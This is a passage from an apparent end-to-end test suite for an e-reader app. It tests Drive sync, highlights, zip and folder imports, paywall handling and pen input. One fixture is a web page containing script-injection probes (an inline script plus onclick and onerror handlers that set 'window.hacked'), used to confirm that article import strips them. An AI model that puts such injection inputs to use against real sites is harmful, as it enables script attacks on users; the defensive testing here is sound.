  const phone = (id, place) => a.evaluate(async ([id, place, bytes]) => { const S = __ns.S, blob = new Blob([new Uint8Array(bytes)], { type: 'application/pdf' }); await S.putFile(id, blob); await S.save('books', id, { title: id, pages: 14, size: blob.size, added: Date.now(), pct: 0, pos: { p: 1, o: 0 }, drive: { uri: 'content://x/' + id, title: id + '.pdf', place, sha: id, mod: 1, saved: Date.now() } }); await S.save('marks', id + 'm', { t: 'hl', book: id, p: 1, o: 0, p2: 1, o2: 9, c: 'y', n: id, q: 'Chapter 1', at: 1 }); }, [id, place, [...T('one.pdf')]]), files = (n) => [...D.values()].filter((f) => f.name === n).length, notes = (n) => a.evaluate((x) => [...__ns.S.marks.values()].filter((m) => m.n === x).length, n);
  await phone('n-cut', 'this phone'); await a.evaluate(async () => { const S = __ns.S, real = S.removeBook; S.removeBook = () => { throw new Error('closed'); }; await __ns.copyToDrive('n-cut', true); S.removeBook = real; }); await a.reload(); await a.waitForFunction(() => window.__ns?.S.booted); await a.evaluate(() => __ns.pushAll()); await idle(a); check('app closed in the middle of a move: one file, one note', files('n-cut.pdf') === 1 && await notes('n-cut') === 1 && await a.evaluate(() => !__ns.S.books.has('n-cut')), `${files('n-cut.pdf')} ${await notes('n-cut')}`);
  await phone('n-tap', 'this phone'); await a.evaluate(async () => { const S = __ns.S, real = S.putFile; S.putFile = async (k, v) => { if (k !== 'n-tap' && v?.size > 9999 && !window.tapped) { window.tapped = 1; __ns.openBook('n-tap'); await new Promise((r) => setTimeout(r, 200)); } return real(k, v); }; await __ns.copyToDrive('n-tap', true); S.putFile = real; }); await shown(a); check('a book opened during its move opens as the Drive copy', await a.evaluate(() => window.tapped && __ns.S.books.get(__ns.R.id)?.drive.uri.startsWith('drive:')) && await notes('n-tap') === 1); await back(a); await idle(a);
  // picked from the device: in Drive at once, still open; one file even after notes are saved, and the other device gets it
  const choose = async (file) => { await a.click('#add'); const [c] = await Promise.all([a.waitForEvent('filechooser'), btn(a, 'This device').click()]); await c.setFiles(file); }, until = async (f) => { for (let i = 0; i < 60 && !f(); i++) await a.waitForTimeout(100); return f(); };
  const mine = Buffer.concat([T('one.pdf'), Buffer.from('\n%mine\n')]); await choose({ name: 'Mine.pdf', mimeType: 'application/pdf', buffer: mine }); await shown(a); check('an imported PDF is in Drive while it is still open', await until(() => files('Mine.pdf') === 1) && await a.evaluate(() => __ns.S.books.get(__ns.R.id).drive.uri.startsWith('local:')));
  await mark(a, 5); await a.evaluate(() => { __ns.S.books.get(__ns.R.id).drive.sha = 'changed by saving'; }); await back(a); await a.waitForFunction(() => [...__ns.S.books.values()].some((x) => x.drive.title === 'Mine.pdf' && x.drive.uri.startsWith('drive:'))); await idle(a); check('its highlight goes into that one Drive file', files('Mine.pdf') === 1 && [...D.values()].find((f) => f.name === 'Mine.pdf').body.includes('/Squiggly')); await sync(a); await sync(b); check('and the other device has it', (await b.locator('#grid').innerText()).includes('Mine') || await b.evaluate(() => [...__ns.S.books.values()].some((x) => x.drive.title === 'Mine.pdf')));
  await a.evaluate(() => localStorage.setItem('ns-phone', 'no')); await choose({ name: 'Private.pdf', mimeType: 'application/pdf', buffer: Buffer.concat([mine, Buffer.from('%2\n')]) }); await shown(a); await back(a); await a.evaluate(() => __ns.pushAll()); check('switched off, it stays on this device', files('Private.pdf') === 0); await a.reload(); await a.waitForFunction(() => window.__ns?.S.booted); await a.evaluate(() => __ns.openBook([...__ns.S.books].find(([, x]) => x.drive.title === 'Private.pdf')[0])); await shown(a); check('and opens again after a restart', true); await back(a); await a.evaluate(() => localStorage.removeItem('ns-phone'));
  await phone('n-one', 'OneDrive'); await a.evaluate(() => __ns.pushAll()); check('OneDrive books are left where they are', files('n-one.pdf') === 0);
},
async extras() {
  const a = await device('E'); await a.click('#add'); await btn(a, 'Google Drive').click(); await btn(a, 'Finance').click(); await btn(a, 'Deep').click(); await btn(a, 'One.pdf').click(); await shown(a); const pos = () => a.evaluate(() => __ns.R.pos.p), key = (l) => a.evaluate((x) => document.querySelector(`[aria-label="${x}"]`).click(), l), at = async (n) => { await a.evaluate((k) => document.querySelector('#scrub').onchange({ target: { value: k } }), n); await a.waitForFunction((k) => __ns.R.pos.p === k, n); };
  await at(9); check('way back shown after a jump', (await a.locator('#goback').innerText()).includes('page 1')); await shot(a, '12-back'); await a.click('#goback'); await a.waitForFunction(() => __ns.R.pos.p === 1); check('and it goes away', await a.locator('#goback').isHidden());
  await at(5); await key('Contents and notes'); await btn(a, 'Notes').click(); await btn(a, 'Pin page 5').click(); await at(12); await a.click('#pin'); await a.waitForFunction(() => __ns.R.pos.p === 5); await a.click('#pin'); await a.waitForFunction(() => __ns.R.pos.p === 12); check('pinned page there and back', true); await shot(a, '13-pin');
  await at(1); await mark(a, 5); await a.evaluate(() => __ns.S.save('marks', 'g1', { t: 'hl', book: __ns.R.id, p: 1, o: 40, p2: 1, o2: 60, c: 'g', n: 'why it matters', q: 'green one', at: 2 })); await key('Contents and notes'); await btn(a, 'Notes').click(); await a.locator('#sheet [aria-label="Only green"]').click(); check('notes filtered by colour', await a.locator('#sheet .it').count() === 1); await shot(a, '14-colours'); await btn(a, 'Review').click(); await btn(a, 'Show my note').click(); check('review card', (await a.locator('#sheet').innerText()).includes('why it matters')); await shot(a, '15-review'); await a.keyboard.press('Escape');
  const f = await a.evaluate(async () => { const { scale, term } = await import('./finance.js'), g = (t, w) => scale(t, t.indexOf(w), w.length)?.is; return [g('revenue of ₹4,500 crore in', 'crore'), g('about 12.5 million users', '12'), g('a 2 lakh crore plan', 'lakh'), g('paid 1,250 mn and', 'mn'), g('in 2024 the crore', '2024') ?? null, g('a 2 lakh crores plan', 'crores'), g('a 2 lac  crore plan', '2'), g('3 lakhs only', 'lakhs'), !!term('ROCE'), term('casa') ?? null, !!term('EBITDA,')]; }); check('lakh, crore, million, billion', JSON.stringify(f) === JSON.stringify(['45 billion', '1.25 crore', '2 trillion', '125 crore', null, '2 trillion', '2 trillion', '300,000', true, null, true]), JSON.stringify(f));
  await a.evaluate(() => document.querySelector('[data-m="page"]').click()); await a.waitForTimeout(500); const w0 = await a.evaluate(() => document.querySelector('#stage').clientWidth); await key('Fit text and keep zoom'); await a.waitForTimeout(500); const w1 = await a.evaluate(() => document.querySelector('#stage').clientWidth); await a.keyboard.press('ArrowRight'); await a.waitForTimeout(500); const w2 = await a.evaluate(() => document.querySelector('#stage').clientWidth); check('margins trimmed and kept on the next page', w1 > w0 * 1.1 && w2 > w0 * 1.1 && await pos() === 2, `${w0} ${w1} ${w2}`); await shot(a, '16-fit'); await key('Whole page'); await a.waitForTimeout(400); check('whole page again', await a.evaluate(() => document.querySelector('#stage').clientWidth) === w0);
  await a.evaluate(() => { Native.speak = (id) => setTimeout(() => window.__spoke(id, true), 40); }); await key('Listen'); await a.waitForTimeout(300); await key('Sleep timer'); await a.waitForTimeout(100); check('sleep timer set', (await a.locator('#listen').textContent()).includes('15 min')); await a.evaluate(() => { __ns.R.speak.until = Date.now() - 1; }); await a.waitForTimeout(300); check('and it stops the voice', await a.evaluate(() => !__ns.R.speak)); await back(a); await idle(a); await a.click('#libNotes'); await a.locator('#sheet [aria-label="Only yellow"]').click(); check('colour filter over all books', await a.locator('#sheet .it').count() === 1);
},
async library() {
  const a = await device('A'), b = await device('B'); for (const [d, f] of [[['Finance', 'Deep'], 'One.pdf'], [[], 'Plain.txt']]) { await a.click('#add'); await btn(a, 'Google Drive').click(); for (const x of d) await btn(a, x).click(); await btn(a, f).click(); await shown(a); await back(a); }
  await a.evaluate(async () => { await __ns.S.save('marks', 'cfg-folders', { t: 'cfg', book: '-', folders: [{ uri: 'drive:finance', name: 'Finance' }] }); }); put({ id: 'new', name: 'Fresh.pdf', mimeType: 'application/pdf', body: Buffer.concat([T('one.pdf'), Buffer.from('\n%2\n')]), parents: ['deep'] }); await sync(a); await a.evaluate(() => __ns.look(true)); await a.waitForSelector('#feed .it'); check('a new file in a followed folder shows up', (await a.locator('#feed').innerText()).includes('Fresh.pdf')); await sync(b); check('followed folders reach the other device', await b.evaluate(() => __ns.S.marks.get('cfg-folders')?.folders.length) === 1);
  await a.locator('.bk', { hasText: 'One' }).locator('.ic').click(); await a.fill('[aria-label="Shelf"]', 'Stories'); await a.keyboard.press('Escape'); await a.waitForFunction(() => [...__ns.S.books.values()].some((x) => x.shelf === 'Stories')); await shot(a, '07-library'); await sync(a); await sync(b); check('shelf reaches the other device', await b.evaluate(() => [...__ns.S.books.values()].some((x) => x.shelf === 'Stories'))); await a.fill('#find', 'one'); check('library search', await a.locator('#grid .bk').count() === 1); await a.fill('#find', '');
  limit = 2; check('busy Google is tried again', await sync(a)); D.delete('txt'); await a.evaluate(() => __ns.look(true)); check('a file deleted in Drive is flagged, not lost', await a.evaluate(() => [...__ns.S.books.values()].some((x) => x.missing)));
  const c = await device('C'); await sync(c); check('after a reinstall the library is back', await c.locator('#grid .bk').count() === 2, String(await c.locator('#grid .bk').count())); 
  const n = await device('N', undefined, false); let to = ''; await n.context().route('https://accounts.google.com/**', (r) => { to = r.request().url(); r.fulfill({ body: 'Google' }); }); await n.click('#add'); await btn(n, 'Connect Google Drive').click(); await shot(n, '10-connect'); await btn(n, 'Connect Google Drive').click(); await n.waitForURL(/accounts\.google/); const g = new URL(to).searchParams; check('connecting goes to Google, and back to this page only', g.get('client_id').endsWith('.apps.googleusercontent.com') && g.get('redirect_uri').startsWith('http://127.0.0.1') && g.get('scope').split(' ').length === 2, to);
},
async web() { // articles, folders, zips
  const a = await device('A'), b = await device('B'), url = 'https://blog.example.com/cash', png = readFileSync(root + '/icon-192.png'); await a.evaluate(() => localStorage.setItem('ns-phone', 'no'));
  PAGES.set(url, { url, type: 'text/html; charset=windows-1252', body: Buffer.from(`<!DOCTYPE html><html><head><title>Cash is king | Blog</title><meta property="og:site_name" content="The Ledger"></head><body><nav><a href="/">Home</a> <a href="/buy">BUY NOW menu</a></nav><article><h1>Cash is king</h1><p>By <span class="byline">Asha Rao</span></p>${P(1)}<p>It costs \u00a320 & that is <a href="/x" onclick="window.hacked=1">fine</a>. ${'More words follow here, plainly. '.repeat(8)}</p><img src="data:image/gif;base64,R0" data-src="/pic.png" onerror="window.hacked=1"><script>window.hacked=1</script>${P(2)}<h2>Second part</h2>${P(3)}${P(4)}${P(5)}${P(6)}${P(7)}${P(8)}</article><aside>Subscribe to our newsletter popup</aside><footer>Copyright footer</footer></body></html>`, 'latin1') }); PAGES.set('https://blog.example.com/pic.png', { url: 'https://blog.example.com/pic.png', type: 'image/png', body: png });
  await a.evaluate((u) => __link(`Cash is king ${u}?utm_source=x&fbclid=1#top`), url).catch(() => {}); PAGES.set(url + '?', PAGES.get(url)); await shown(a); const t = await a.locator('#flow').innerText(); await shot(a, '11-article');
  check('a shared article opens as a book', /Paragraph 1 of/.test(t) && t.includes('£20 & that')); check('without menus and adverts', !/BUY NOW|newsletter|footer/i.test(t)); check('nothing in the page can run', !await a.evaluate(() => window.hacked)); check('its picture is there', await a.locator('#flow figure img').count() === 1);
  await mark(a, 6, 3); await back(a); const book = () => a.evaluate(() => [...__ns.S.books.values()].find((x) => x.web)); check('it knows where it came from', (await book()).web === url && (await book()).site === 'The Ledger'); check('no complaint that it is read-only', await a.locator('#sheet').isHidden());
  PAGES.delete(url); await a.reload(); await a.waitForFunction(() => window.__ns?.S.booted); await a.evaluate((u) => __link(u), url); await shown(a); check('shared again it opens from here, with its highlight, no internet needed', await a.evaluate(() => __ns.S.books.size === 1 && __ns.S.marks.size === 1)); await back(a);
  await a.evaluate(() => __link('just some words')); check('text without a link is explained', (await a.locator('#sheet').innerText()).includes('No link')); await a.evaluate(() => __link('https://nowhere.example.com/a')); await a.waitForFunction(() => /could not be reached/.test(document.querySelector('#sheet').innerText)); check('an unreachable page is explained', true);
  PAGES.set('https://login.example.com/', { url: 'https://login.example.com/', type: 'text/html', body: '<p>Please sign in</p>' }); await a.evaluate(() => __link('https://login.example.com/')); await a.waitForFunction(() => /No article was found/.test(document.querySelector('#sheet').innerText)); check('a page without an article too', true);
  PAGES.set('https://x.example.com/r.pdf', { url: 'https://x.example.com/r.pdf', type: 'application/pdf', body: T('one.pdf') }); await a.evaluate(() => __link('see https://x.example.com/r.pdf.')); await shown(a); check('a link to a PDF opens the PDF', (await a.locator('#flow').innerText()).includes('Working capital')); await back(a);
  await a.evaluate(() => { localStorage.removeItem('ns-phone'); return __ns.pushAll(); }); await idle(a); const up = [...D.values()].find((f) => f.name === 'Cash is king.epub'); check('the article goes to Drive as a book with its highlight', !!up && up.body.includes('nightstand.json')); await sync(a); await sync(b); check('and is an article on the other device too', await b.evaluate(() => [...__ns.S.books.values()].some((x) => x.site === 'The Ledger')));
  // a zip with folders, a zip in the zip, rubbish, a locked name and the same book twice
  const make = (files) => a.evaluate(async (l) => { const { zip } = await import('./epub.js'); return [...new Uint8Array(await zip(l.map(([n, b]) => [n, new Uint8Array(b)])).arrayBuffer())]; }, files.map(([n, x]) => [n, [...x]])).then((x) => Buffer.from(x)), v = (n) => Buffer.concat([T('one.pdf'), Buffer.from(`\n%${n}\n`)]);
  const inner = await make([['deep/Inner.pdf', v(1)], ['x.exe', Buffer.from('MZ')]]), outer = await make([['Books/Finance/First.pdf', v(2)], ['Books/Lamp.epub', T('book.epub')], ['Books/more.zip', inner], ['Books/Same.pdf', v(2)], ['Books/broken.pdf', Buffer.from('not a pdf \0 at all')], ['__MACOSX/Books/._First.pdf', Buffer.from('x')], ['notes.txt', Buffer.from('Some plain words.\n\nAnd more.')]]);
  const n0 = await a.evaluate(() => __ns.S.books.size); await a.click('#add'); let [c] = await Promise.all([a.waitForEvent('filechooser'), btn(a, 'This device').click()]); await c.setFiles({ name: 'All.zip', mimeType: 'application/zip', buffer: outer }); await a.waitForFunction(() => /Import finished/.test(document.querySelector('#sheet').innerText), null, { timeout: 20000 }); const settled = () => a.waitForFunction(() => ![...__ns.S.books.values()].some((x) => /^local:/.test(x.drive.uri)), null, { timeout: 20000 }).catch(() => {}); const said = await a.locator('#sheet').innerText(); await shot(a, '12-import');
  await settled(); await idle(a); check('everything in a zip comes in, zips inside it too', await a.evaluate(() => __ns.S.books.size) === n0 + 4 && /4 books added/.test(said) && /1 already/.test(said), said); check('and what could not be opened is named', /broken\.pdf/.test(said) && !/exe|MACOSX/.test(said)); await btn(a, 'Done').click();
  check('they all reach Drive, once each', ['First.pdf', 'Inner.pdf', 'Lamp.epub'].every((n) => [...D.values()].filter((f) => f.name === n && f.id !== 'epub').length === 1), [...D.values()].map((f) => f.name).join());
  const dirs = [...D.values()].filter((f) => f.name === 'Finance' && f.id !== 'finance'), first = [...D.values()].find((f) => f.name === 'First.pdf'), inn = [...D.values()].find((f) => f.name === 'Inner.pdf'); check('and sit in a folder per subject, inside the Nightstand folder', dirs.length === 1 && first.parents[0] === dirs[0].id && inn.parents[0] === dirs[0].id && D.get(dirs[0].parents[0]).name === 'Nightstand', JSON.stringify([dirs, first?.parents, inn?.parents])); 
  const { mkdtempSync, mkdirSync, writeFileSync, rmSync } = await import('node:fs'), { tmpdir } = await import('node:os'), dir = mkdtempSync(tmpdir() + '/ns-'); mkdirSync(dir + '/Sub/Deeper', { recursive: true }); writeFileSync(dir + '/A.pdf', v(5)); writeFileSync(dir + '/Sub/Deeper/B.pdf', v(6)); writeFileSync(dir + '/Sub/photo.jpg', 'x');
  const n1 = await a.evaluate(() => __ns.S.books.size); await a.click('#add'); const { readFileSync: rd } = await import('node:fs'); // handed over in the page, because Chrome without a screen on Linux never finishes choosing a folder
  await a.evaluate((l) => { const P = HTMLInputElement.prototype, was = P.click; P.click = function () { if (!this.webkitdirectory) return was.call(this); P.click = was; const fs = l.map(([path, b]) => { const f = new File([new Uint8Array(b)], path.split('/').pop()); Object.defineProperty(f, 'webkitRelativePath', { value: 'Mine/' + path }); return f; }); Object.defineProperty(this, 'files', { value: fs }); this.dispatchEvent(new Event('change')); }; }, ['A.pdf', 'Sub/Deeper/B.pdf', 'Sub/photo.jpg'].map((f) => [f, [...rd(dir + '/' + f)]])); await btn(a, 'A whole folder').click(); await a.waitForFunction(() => /Import finished/.test(document.querySelector('#sheet').innerText), null, { timeout: 20000 }); check('a whole folder comes in, folders inside it too', await a.evaluate(() => __ns.S.books.size) === n1 + 2); await btn(a, 'Done').click(); { const heads = await a.locator('#grid h2').allInnerTexts(); check('the library is laid out by folder and subfolder, the rest under Other books', heads.some((x) => /^Mine 1/.test(x)) && heads.some((x) => /^Mine › Deeper 1/.test(x)) && heads.some((x) => /^Other books/.test(x)), heads.join('|')); await shot(a, '14-shelves'); } rmSync(dir, { recursive: true });
  check('a browser never hands out its key to the whole Drive', await a.evaluate(() => __ns.File.cloud.aiToken().then(() => 'given', (e) => e?.code)) === 'unavailable');
},
async articles() { // Substack overlays, unhiding public text, paid hard rules (all marking variants), siteLogin, ordinary prose
  const a = await device('A'); await a.evaluate(() => localStorage.setItem('ns-phone', 'no'));
  const read = (html, url, opts) => a.evaluate(async ([h, u, o]) => {
    const { articleFromHtml } = await import('./article.js');
    const { openEpub } = await import('./epub.js');
    const res = await articleFromHtml(h, u, o);
    const ep = await openEpub(res.blob);
    let text = '';
    for (let p = 1; p <= ep.numPages; p++) { const c = await ep.raw(p); text += c.text + '\n'; }
    return { text, partial: !!res.partial, site: res.site, name: res.name };
  }, [html, url, opts]);
  const longP = (tag, n) => `<p>${`${tag} sentence number ${n} explains clearly how cash flow behaves across business cycles and why margins matter over time. `.repeat(4)}</p>`;

  // 1. Public Substack-like page with subscribe/login/dialog overlays, blur, max-height/overflow clip, fade overlay
  const subPub = `<!doctype html><html><head><title>Open Essay</title><meta property="og:site_name" content="SubTest"></head><body>
    <div class="subscription-widget-wrap"><p>Subscribe now to get every post!</p><button>Subscribe</button></div>
    <div class="subscribe-dialog" role="dialog"><p>Log in or subscribe to continue reading this popup.</p></div>
    <div class="cookie-banner"><p>Accept all cookies banner</p></div>
    <article><h1>Open Essay</h1>
      ${longP('First', 1)}
      <div style="max-height:80px;overflow:hidden;filter:blur(4px)">${longP('BlurredPublic', 2)}${longP('HiddenPublic', 3)}</div>
      <div style="position:absolute;bottom:0;background:linear-gradient(transparent,white)"></div>
      <div class="paywall-login"><p>Already a subscriber? Log in here.</p></div>
      ${longP('Closing', 4)}
    </article></body></html>`;
  const r1 = await read(subPub, 'https://sub.example.com/p/open');
  check('public Substack removes subscribe/login/cookie dialogs', !/Accept all cookies|Subscribe now to get|Already a subscriber|popup/i.test(r1.text), r1.text.slice(0, 300));
  check('public Substack unhides blur/max-height/overflow text and is not partial', !r1.partial && r1.text.includes('BlurredPublic') && r1.text.includes('HiddenPublic') && r1.text.includes('Closing'), r1.text.slice(0, 400));

  // 2. Public fallback from window._preloads.post.body_html (JSON.parse string form) and JSON-LD articleBody
  const preJson = JSON.stringify({ post: { audience: 'everyone', title: 'Preload Post', body_html: longP('PreloadBody', 1) + longP('PreloadBody', 2) + longP('PreloadBody', 3), publishedBylines: [{ name: 'Asha' }] }, pub: { name: 'PrePub' } });
  const rPre = await read(`<!doctype html><html><body><div id="root"></div><script>window._preloads = JSON.parse(${JSON.stringify(preJson)});</script></body></html>`, 'https://sub.example.com/p/preload');
  check('public window._preloads body_html fallback works', !rPre.partial && rPre.text.includes('PreloadBody') && rPre.site === 'PrePub', JSON.stringify({ p: rPre.partial, s: rPre.site, t: rPre.text.slice(0, 120) }));

  const rLd = await read(`<!doctype html><html><head><script type="application/ld+json">${JSON.stringify({ '@type': 'NewsArticle', headline: 'LD Story', isAccessibleForFree: true, publisher: { name: 'LD Press' }, articleBody: 'LDParagraph one explains carefully why liquidity matters when markets freeze unexpectedly.\n\nLDParagraph two adds enough public text so that the article stands on its own cleanly and completely.' })}</script></head><body><p>Loading…</p></body></html>`, 'https://news.example.com/ld');
  check('public JSON-LD articleBody fallback works', !rLd.partial && rLd.text.includes('LDParagraph one') && rLd.text.includes('LDParagraph two'), rLd.text.slice(0, 200));

  // 3. Paid hard rule — ALL marking variants: boolean false, "False", schema URL False, nested hasPart, Substack audience != everyone, .paywall block
  const END = "The free part ends here. The rest is for this site's members.";
  const paidVariants = [
    ['jsonld bool false', `<script type="application/ld+json">${JSON.stringify({ '@type': 'Article', isAccessibleForFree: false, articleBody: 'SECRET_PAID_JSONLD_BODY '.repeat(20) })}</script>`],
    ['jsonld string False', `<script type="application/ld+json">${JSON.stringify({ '@type': 'Article', isAccessibleForFree: 'False', articleBody: 'SECRET_PAID_JSONLD_BODY '.repeat(20) })}</script>`],
    ['jsonld schema False', `<script type="application/ld+json">${JSON.stringify({ '@type': 'Article', isAccessibleForFree: 'https://schema.org/False', articleBody: 'SECRET_PAID_JSONLD_BODY '.repeat(20) })}</script>`],
    ['jsonld nested hasPart', `<script type="application/ld+json">${JSON.stringify({ '@graph': [{ '@type': 'NewsArticle', hasPart: [{ '@type': 'WebPageElement', isAccessibleForFree: 'False', cssSelector: '.locked' }] }], articleBody: 'SECRET_PAID_JSONLD_BODY '.repeat(20) })}</script>`],
    ['substack audience only_paid', `<script>window._preloads = JSON.parse(${JSON.stringify(JSON.stringify({ post: { audience: 'only_paid', body_html: '<p>' + 'SECRET_PAID_PRELOAD '.repeat(20) + '</p>' } }))});</script>`],
    ['substack audience only_free', `<script>window._preloads = {"post":{"audience":"only_free","body_html":"<p>${'SECRET_PAID_PRELOAD '.repeat(20)}</p>"}};</script>`],
    ['paywall block', ''],
  ];
  for (const [label, head] of paidVariants) {
    const pw = label === 'paywall block' ? `<div class="paywall"><p>${'SECRET_PAYWALL_BLOCK '.repeat(20)}</p></div>` : `<div class="locked" style="display:none">${'SECRET_HIDDEN_DOM '.repeat(20)}</div><div style="filter:blur(5px)">${'SECRET_BLUR_DOM '.repeat(20)}</div>`;
    const html = `<!doctype html><html><head><title>Paid Post</title>${head}</head><body><article><h1>Paid Post</h1>${longP('FreeTeaser', 1)}${pw}</article></body></html>`;
    const r = await read(html, 'https://paid.example.com/p/' + encodeURIComponent(label));
    check(`paid (${label}): free part only, partial, no secret text`, r.partial && r.text.includes('FreeTeaser') && r.text.includes(END) && !/SECRET_/.test(r.text), r.text.slice(0, 300));
  }

  // 4. loggedIn=true keeps exactly what the page shows and does not mark partial
  const loggedHtml = `<!doctype html><html><head><title>Member Post</title><script type="application/ld+json">${JSON.stringify({ '@type': 'Article', isAccessibleForFree: false })}</script></head><body><article><h1>Member Post</h1>${longP('FreeTeaser', 1)}<div class="paywall">${longP('MemberFullBody', 2)}${longP('MemberExtra', 3)}</div></article></body></html>`;
  const rLog = await read(loggedHtml, 'https://paid.example.com/p/member', { loggedIn: true });
  check('loggedIn=true keeps full visible article and is not partial', !rLog.partial && rLog.text.includes('MemberFullBody') && !rLog.text.includes(END), rLog.text.slice(0, 300));

  // 5. Ordinary article containing "subscribe" and "log in" in its own sentences keeps them
  const ordinary = `<!doctype html><html><head><title>Plain Thoughts</title></head><body><article><h1>Plain Thoughts</h1><p>Many readers ask whether they should subscribe to a quiet weekly paper instead of chasing headlines all day. When I log in to my bank account each Friday I notice how calm habits beat frantic trading every single time. This ordinary essay deliberately talks about how people subscribe and log in without any popup.</p>${longP('OrdinaryBody', 2)}${longP('OrdinaryBody', 3)}</article></body></html>`;
  const rOrd = await read(ordinary, 'https://blog.example.com/ordinary');
  check('ordinary article keeps subscribe and log in in its own sentences', !rOrd.partial && rOrd.text.includes('should subscribe to') && rOrd.text.includes('When I log in to'), rOrd.text.slice(0, 300));

  // 6. siteLogin flow through openLink (both partial toast button and error sheet button)
  PAGES.set('https://paid2.example.com/post', { url: 'https://paid2.example.com/post', type: 'text/html', body: `<!doctype html><html><head><title>Gate Story</title></head><body><article><h1>Gate Story</h1>${longP('TeaserOnly', 1)}<div class="paywall"><p>SECRET_PAYWALL_DATA</p></div></article></body></html>` });
  await a.evaluate((memberHtml) => {
    window.Native.siteLogin = (cb, url) => setTimeout(() => window.__cb(cb, { url, html: memberHtml }), 30);
  }, `<!doctype html><html><head><title>Gate Story</title></head><body><article><h1>Gate Story</h1>${longP('TeaserOnly', 1)}${longP('UnlockedMemberText', 2)}${longP('UnlockedMemberText', 3)}</article></body></html>`);
  await a.evaluate(() => __ns.openLink('https://paid2.example.com/post'));
  await shown(a);
  check('partial article offers non-blocking Sign in to this site button', (await a.locator('#toast button', { hasText: 'Sign in to this site' }).count()) === 1 && (await a.locator('#flow').innerText()).includes('TeaserOnly'));
  await a.locator('#toast button', { hasText: 'Sign in to this site' }).click();
  await a.waitForFunction(() => document.querySelector('#flow')?.innerText.includes('UnlockedMemberText'), null, { timeout: 15000 });
  const afterLogin = await a.locator('#flow').innerText();
await a.waitForTimeout(300); const webs = () => a.evaluate(() => [...__ns.S.books.values()].filter((b) => /paid2/.test(b.web || '')).map((b) => !!b.part)); check('the full text takes the place of the free part', JSON.stringify(await webs()) === '[false]', JSON.stringify(await webs()));
  check('siteLogin replaces partial with full member article', afterLogin.includes('UnlockedMemberText') && !afterLogin.includes(END) && !afterLogin.includes('SECRET_PAYWALL_DATA'));
  await back(a);

  // a free part you wrote in is never thrown away
  PAGES.set('https://paid3.example.com/post', { url: 'https://paid3.example.com/post', type: 'text/html', body: PAGES.get('https://paid2.example.com/post').body.replaceAll('Gate Story', 'Noted Story') });
  await a.evaluate(() => __ns.openLink('https://paid3.example.com/post')); await shown(a); await mark(a, 5); await back(a); await a.evaluate(() => { document.querySelector('#toast').hidden = true; return __ns.openLink('https://paid3.example.com/post'); }); await shown(a);
  check('opened again, the free part offers the sign-in again', await a.locator('#toast button', { hasText: 'Sign in to this site' }).isVisible()); await a.locator('#toast button', { hasText: 'Sign in to this site' }).click(); await a.waitForFunction(() => document.querySelector('#flow')?.innerText.includes('UnlockedMemberText')); await a.waitForTimeout(300);
  check('a free part with your highlight stays, the full one is opened from now on', await a.evaluate(() => { const l = [...__ns.S.books].filter(([, b]) => /paid3/.test(b.web || '')); return l.length === 2 && l.some(([id, b]) => b.part && __ns.S.marksOf(id).length === 1); })); await back(a); await a.evaluate(() => __ns.openLink('https://paid3.example.com/post')); await shown(a); check('the full one', (await a.locator('#flow').innerText()).includes('UnlockedMemberText')); await back(a);
  const seen = await read(`<html><head><title>Seen</title></head><body><article><h1>Seen story</h1>${longP('SeenText', 1)}${longP('SeenText', 2)}<div data-ns-unseen="">${longP('NotShownToMember', 3)}</div></article></body></html>`, 'https://paid.example.com/seen', { loggedIn: true }); check('after signing in: only what the site shows', seen.text.includes('SeenText') && !seen.text.includes('NotShownToMember'));
  const tpl = await read(`<html><head><title>Tpl</title><script type="application/ld+json">{"@context":"https://schema.org","@type":"Article","headline":"Tpl","author":{"@type":"Person","name":"Ada Writer"}}</script></head><body><article><h1>Free story</h1>${longP('FreeAll', 1)}${longP('FreeAll', 2)}<div class="paywall"></div></article></body></html>`, 'https://free.example.com/tpl'); check('an empty paywall box is not a paid article, the author is found', !tpl.partial && tpl.text.includes('Ada Writer'), tpl.text.slice(0, 200));

  // Also test unreadable page -> error sheet offers Sign in to this site
  PAGES.set('https://wall.example.com/post', { url: 'https://wall.example.com/post', type: 'text/html', body: '<p>Please sign in</p>' });
  await a.evaluate(() => __ns.openLink('https://wall.example.com/post'));
  await a.waitForFunction(() => /Sign in to this site/.test(document.querySelector('#sheet')?.innerText || ''), null, { timeout: 10000 });
  await a.locator('#sheet button', { hasText: 'Sign in to this site' }).click();
  await a.waitForFunction(() => document.querySelector('#flow')?.innerText.includes('UnlockedMemberText'), null, { timeout: 15000 });
  check('unreadable page error sheet offers Sign in to this site and loads member page', true);
  await back(a);
},
async pen() { // a tablet with an S Pen
  const a = await device('T', { width: 1280, height: 800 }), d = await a.context().newCDPSession(a).catch(() => null); if (!d) return check('pen is tried in Chrome only', true); await open(a, 'Finance'); await btn(a, 'Deep').click(); await btn(a, 'One.pdf').click(); await shown(a);
  check('letting go of memory keeps the page', await a.evaluate(async () => { await new Promise((r) => setTimeout(r, 1200)); __trim(); const left = __ns.R.x.rawC.size; await new Promise((r) => setTimeout(r, 300)); return left > 0 && left <= 3 && /Working capital/.test(document.querySelector('#flow').textContent); })); check('two pages side by side', await a.evaluate(() => getComputedStyle(document.querySelector('#flow')).getPropertyValue('--cw').replace('px', '') < 640)); await a.evaluate(() => document.querySelector('[data-m="page"]').click()); await a.waitForTimeout(900);
  const pen = async (pts, buttons = 1) => { const ev = (type, [x, y]) => d.send('Input.dispatchMouseEvent', { type, x, y, button: buttons & 2 ? 'right' : 'left', buttons, clickCount: 1, pointerType: 'pen' }); await ev('mousePressed', pts[0]); for (const p of pts.slice(1)) await ev('mouseMoved', p); await d.send('Input.dispatchMouseEvent', { type: 'mouseReleased', x: pts.at(-1)[0], y: pts.at(-1)[1], button: buttons & 2 ? 'right' : 'left', buttons: 0, clickCount: 1, pointerType: 'pen' }); await a.waitForTimeout(150); }, ink = () => a.evaluate(() => [...__ns.S.marks.values()].filter((m) => m.t === 'ink').reduce((n, m) => n + m.s.length, 0));
  await pen([[600, 300], [620, 310], [660, 330], [700, 340]]); check('the pen writes without choosing a tool', await ink() === 1); await pen([[600, 400], [640, 410], [700, 430]]); check('and goes on writing', await ink() === 2); await shot(a, '15-pen');
  { const p0 = await a.evaluate(() => __ns.R.pos.p); const T = (type, pts) => d.send('Input.dispatchTouchEvent', { type, touchPoints: pts.map(([x, y], id) => ({ x, y, id })) });
    await T('touchStart', [[760, 450]]); for (const x of [700, 640]) await T('touchMove', [[x, 450]]); await T('touchStart', [[640, 450], [500, 450]]); await T('touchEnd', []); await a.waitForTimeout(500);
